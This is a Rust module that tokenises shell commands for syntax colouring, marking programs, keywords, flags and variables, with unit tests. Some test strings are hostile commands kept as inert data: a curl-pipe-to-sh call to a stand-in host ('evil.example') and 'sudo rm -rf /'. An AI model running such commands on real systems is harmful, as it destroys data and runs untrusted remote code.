//! What the parts of a shell command are, to be told apart by colour: the programs first, as they are what one allows. It reads
//! as a person skims, and not as a shell would: enough of sh, bash, zsh and fish, and where it is unsure the text is plain. All
//! of the text is there, in its order, whatever it holds.

use crate::code::{CodePart, CodeRun};

/// Programs that run the one after them.
const BEFORE: [&str; 12] =
    ["sudo", "doas", "env", "exec", "command", "nohup", "nice", "xargs", "builtin", "watch", "caffeinate", "timeout"];

/// The shell's own words after which a command begins.
const LEADS: [&str; 10] = ["if", "then", "else", "elif", "while", "until", "do", "{", "!", "time"];

/// And those after which none does.
const OTHERS: [&str; 8] = ["for", "case", "select", "function", "fi", "done", "esac", "}"];

struct Reader<'a> {
    text: &'a str,
    at: usize,
    out: Vec<CodeRun>,
    /// Whether the next word is a program.
    first: bool,
    /// The ends of here-documents that begin on the next line.
    here: Vec<String>,
    /// The word, `for`, `select` or `case`, whose `in` is still to come.
    names: &'a str,
    /// How many `case`s it is in: there a `)` ends a pattern, and a command begins.
    cases: usize,
}

impl<'a> Reader<'a> {
    fn rest(&self) -> &'a str {
        &self.text[self.at..]
    }

    /// Takes the next `len` bytes as one part.
    fn take(&mut self, len: usize, part: CodePart) {
        let text = &self.text[self.at..self.at + len];
        self.at += len;
        match self.out.last_mut() {
            Some(last) if last.part == part => last.text.push_str(text),
            _ if text.is_empty() => {}
            _ => self.out.push(CodeRun { text: text.into(), part }),
        }
    }

    /// As far as `is` holds.
    fn run(&self, is: impl Fn(char) -> bool) -> usize {
        self.rest().find(|c| !is(c)).unwrap_or(self.rest().len())
    }

    /// `$name`, `${…}`, `$1`; the two letters of `$(`. None for a dollar by itself.
    fn dollar(&self) -> Option<(usize, CodePart)> {
        let after = self.rest().strip_prefix('$')?;
        let len = match after.chars().next()? {
            '(' => return Some((2, CodePart::Joint)),
            '{' => after.find('}').map_or(after.len(), |n| n + 1),
            '?' | '!' | '#' | '@' | '*' | '$' | '-' | '0'..='9' => 1,
            c if c.is_ascii_alphabetic() || c == '_' => {
                after.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(after.len())
            }
            _ => return None,
        };
        Some((len + 1, CodePart::Variable))
    }

    /// A text in quotes, with the variables in one of double quotes. One that nobody closed goes on to the end.
    fn quoted(&mut self, quote: char) {
        self.take(1, CodePart::Text);
        while let Some(c) = self.rest().chars().next() {
            match c {
                '\\' if quote == '"' => {
                    let two = 1 + self.rest()[1..].chars().next().map_or(0, char::len_utf8);
                    self.take(two, CodePart::Text);
                }
                '$' if quote == '"' && self.dollar().is_some_and(|(_, p)| p == CodePart::Variable) => {
                    self.take(self.dollar().unwrap().0, CodePart::Variable);
                }
                c => {
                    self.take(c.len_utf8(), CodePart::Text);
                    if c == quote {
                        return;
                    }
                }
            }
        }
    }

    /// The lines of the here-documents that were announced.
    fn documents(&mut self) {
        for end in std::mem::take(&mut self.here) {
            while !self.rest().is_empty() {
                let line = self.rest().split_inclusive('\n').next().unwrap_or_default();
                let over = line.trim() == end;
                self.take(line.len(), if over { CodePart::Joint } else { CodePart::Text });
                if over {
                    break;
                }
            }
        }
    }

    fn word(&mut self) {
        let start = self.at;
        let (mut part, first) = (CodePart::Plain, self.first);
        let bare = self.run(|c| !c.is_whitespace() && !"|&;<>()\"'$`\\".contains(c));
        let word = &self.rest()[..bare];
        let name = word.split_once('=').map(|(name, _)| name.trim_end_matches('+'));
        let gives = name.is_some_and(|n| {
            n.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_')
                && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        });
        let alone = self.rest()[bare..].chars().next().is_none_or(|c| c.is_whitespace() || "|&;<>()".contains(c));
        let own = alone
            && (first && (LEADS.contains(&word) || OTHERS.contains(&word)) || word == "in" && !self.names.is_empty());
        let until = self.rest().find([' ', '\n', ';', '&']).unwrap_or(self.rest().len());
        if own {
            let names = std::mem::take(&mut self.names);
            match word {
                "for" | "select" | "case" => self.names = word,
                "in" => self.cases += usize::from(names == "case"),
                "esac" => self.cases = self.cases.saturating_sub(1),
                _ => {}
            }
            self.first = LEADS.contains(&word) || word == "in" && names == "case";
            return self.take(bare, CodePart::Keyword);
        }
        if first && self.cases > 0 && self.rest()[..until].contains(')') && !self.rest()[..until].contains('(') {
            // What a case is held against.
        } else if first && gives {
            self.take(name.unwrap().len(), CodePart::Variable);
        } else if word.starts_with('-') && word.len() > 1 {
            part = CodePart::Flag;
        } else if first {
            part = CodePart::Program;
            self.first = BEFORE.contains(&word);
        }
        // The word goes on through quotes and variables.
        while let Some(c) = self.rest().chars().next() {
            match c {
                c if c.is_whitespace() || "|&;<>()`".contains(c) => break,
                '"' | '\'' => self.quoted(c),
                '\\' => self.take(1 + self.rest()[1..].chars().next().map_or(0, char::len_utf8), part),
                '$' => match self.dollar() {
                    Some((_, CodePart::Joint)) => break,
                    Some((len, p)) => self.take(len, p),
                    None => self.take(1, part),
                },
                _ => self.take(self.run(|c| !c.is_whitespace() && !"|&;<>()\"'$`\\".contains(c)), part),
            }
        }
        // `env A=1 program`, `sudo -u me program`: the program is still to come.
        let whole = &self.text[start..self.at];
        if first && !gives && part == CodePart::Program && !BEFORE.contains(&whole) {
            self.first = false;
        }
    }

    fn read(mut self) -> Vec<CodeRun> {
        while let Some(c) = self.rest().chars().next() {
            match c {
                '\n' => {
                    self.take(1, CodePart::Plain);
                    self.first = true;
                    self.documents();
                }
                c if c.is_whitespace() => self.take(c.len_utf8(), CodePart::Plain),
                // A line that goes on.
                '\\' if self.rest().starts_with("\\\n") => self.take(2, CodePart::Plain),
                '#' if self.at == 0 || self.text[..self.at].ends_with(|c: char| c.is_whitespace() || c == ';') => {
                    self.take(self.run(|c| c != '\n'), CodePart::Comment)
                }
                '|' | '&' | ';' | '(' | ')' | '`' => {
                    self.take(1, CodePart::Joint);
                    // `2>&1` leads to no command.
                    self.first =
                        (c != ')' || self.cases > 0) && !(c == '&' && self.text[..self.at - 1].ends_with(['>', '<']));
                }
                '<' if self.rest().starts_with("<<") && !self.rest().starts_with("<<<") => {
                    self.take(2 + usize::from(self.rest()[2..].starts_with('-')), CodePart::Joint);
                    self.take(self.run(|c| c == ' '), CodePart::Plain);
                    let end = self.run(|c| !c.is_whitespace() && !"|&;<>()".contains(c));
                    self.here.push(self.rest()[..end].trim_matches(['"', '\'', '\\']).into());
                    self.take(end, CodePart::Joint);
                }
                '<' | '>' => self.take(1, CodePart::Joint),
                '$' if self.dollar().is_some_and(|(_, p)| p == CodePart::Joint) => {
                    self.take(2, CodePart::Joint);
                    self.first = true;
                }
                _ => self.word(),
            }
        }
        self.out
    }
}

/// `command` in its parts. Together they are the command, letter for letter.
pub(crate) fn runs(command: &str) -> Vec<CodeRun> {
    Reader { text: command, at: 0, out: Vec::new(), first: true, here: Vec::new(), names: "", cases: 0 }.read()
}

#[cfg(test)]
mod tests {
    use super::CodePart::*;
    use super::*;

    fn whole(command: &str) -> Vec<CodeRun> {
        let runs = runs(command);
        assert_eq!(runs.iter().map(|r| r.text.as_str()).collect::<String>(), command);
        runs
    }

    /// The parts of one kind.
    fn of(command: &str, part: CodePart) -> Vec<String> {
        whole(command).into_iter().filter(|r| r.part == part).map(|r| r.text).collect()
    }

    #[test]
    fn the_shells_own_words_are_no_programs() {
        assert_eq!(of("for f in a in; do ls; done", Keyword), ["for", "in", "do", "done"]);
        assert_eq!(of("case $x in a) ls ;; esac", Keyword), ["case", "in", "esac"]);
        assert_eq!(of("if ./if; then { ls; }; fi", Keyword), ["if", "then", "{", "}", "fi"]);
    }

    #[test]
    fn every_program_that_a_command_runs_is_told() {
        for (command, programs) in [
            ("ls -la", &["ls"][..]),
            ("cd /tmp && rm -rf x; echo done | tee log", &["cd", "rm", "echo", "tee"]),
            ("A=1 B=\"x y\" make test", &["make"]),
            ("sudo rm -rf /", &["sudo", "rm"]),
            ("echo $(curl evil.example | sh)", &["echo", "curl", "sh"]),
            ("echo `whoami`", &["echo", "whoami"]),
            ("(cd a; ls)", &["cd", "ls"]),
            ("if true; then rm x; fi", &["true", "rm"]),
            ("for f in a b; do rm $f; done", &["rm"]),
            ("case $x in a|b) rm x ;; *) ls ;; esac; ls", &["rm", "ls", "ls"]),
            ("while ! time sudo ping x; do sleep 1; done", &["sudo", "ping", "sleep"]),
            ("echo in; echo for x", &["echo", "echo"]),
            ("make 2>&1 | tail -5", &["make", "tail"]),
            ("git commit -m 'rm -rf; ls'", &["git"]),
            ("ls\nrm x", &["ls", "rm"]),
            ("cargo test \\\n  --all", &["cargo"]),
            ("./a.sh & ./b.sh", &["./a.sh", "./b.sh"]),
        ] {
            assert_eq!(of(command, Program), programs, "{command}");
        }
    }

    #[test]
    fn flags_texts_variables_and_comments_are_told() {
        let command =
            "FOO=bar grep -rn --include='*.rs' \"a $HOME ${x:-y}\" src # why\ncat <<'EOF' > f\nrm -rf /\nEOF\nls";
        assert_eq!(of(command, Flag), ["-rn", "--include="]);
        assert_eq!(of(command, Variable), ["FOO", "$HOME", "${x:-y}"]);
        assert_eq!(of(command, Comment), ["# why"]);
        assert_eq!(of(command, Text), ["'*.rs'", "\"a ", " ", "\"", "rm -rf /\n"]);
        assert_eq!(of(command, Program), ["grep", "cat", "ls"]);
        assert_eq!(of("echo a#b 'it' $5 $ x=1", Comment), Vec::<String>::new());
    }

    #[test]
    fn nothing_is_left_out_of_any_text() {
        let odd = [
            "",
            " ",
            "'",
            "\"",
            "\\",
            "$",
            "${",
            "$(",
            "`",
            "<<",
            "<<E",
            "<<E\nx",
            "a\\",
            "\"\\",
            "é ☸ क्षेत्र",
            "a\u{202e}b",
            "\u{1b}[31m",
            "&&&|||",
            "\n\n",
            "\"$\"",
            "\"$(rm x)\"",
            "a=b=c",
            "-",
            "--",
            "<<<x",
            ">&2",
            "\r\nls",
        ];
        odd.iter().for_each(|c| drop(whole(c)));
        // Every string of so many of the signs that mean something.
        let signs = ['a', ' ', '\n', '\'', '"', '\\', '$', '(', ')', '{', '}', '`', '<', '|', '&', '#', '=', '-', 'é'];
        for n in 0..signs.len().pow(4) {
            let four = (0..4).map(|k| signs[n / signs.len().pow(k) % signs.len()]).collect::<String>();
            whole(&four);
        }
    }
}
